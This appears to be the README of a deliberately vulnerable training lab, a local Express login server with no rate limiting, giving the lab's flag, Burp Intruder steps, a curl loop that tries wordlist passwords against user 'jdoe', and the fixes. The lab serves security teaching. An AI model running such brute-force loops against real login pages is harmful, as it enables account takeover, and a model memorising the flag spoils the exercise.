# Brute Force / No Rate Limit — Easy

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express
**Difficulty:** Easy — zero protections

## Real-World Context

"No rate limiting on /login" is still one of the most commonly reported (and paid) findings in bug bounty programs — no clever bypass needed, the protection just isn't there at all.

## Objective

Brute-force `jdoe`'s password using the provided wordlist.

Flag: `FLAG{bruteforce_easy_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8201
```
Visit: `http://localhost:8201/login`

## Tools to Use

- **Burp Suite Intruder** — capture a login attempt, send to Intruder, mark the `password` parameter as the payload position, load `wordlist.txt` as the payload list, attack, then check response lengths/status for the outlier.
- **curl** — for a fast scripted loop, no Burp needed.

## Hints

1. There's a `wordlist.txt` in this folder — 20 common passwords.
2. Nothing stops you from trying all 20 back to back. Watch what response length/status changes when you hit the right one.

## Curl Hints

```bash
while read -r pw; do
  echo -n "$pw -> "
  curl -s -o /dev/null -w "%{http_code}\n" -X POST http://localhost:8201/login -d "username=jdoe&password=$pw"
done < wordlist.txt
```

## What's Actually Happening

There is, quite literally, no rate limiting, lockout, or CAPTCHA logic anywhere in this server. Every request is treated independently, forever. The fix is any of: rate limiting per account/IP, exponential backoff, CAPTCHA after N failures, or MFA.
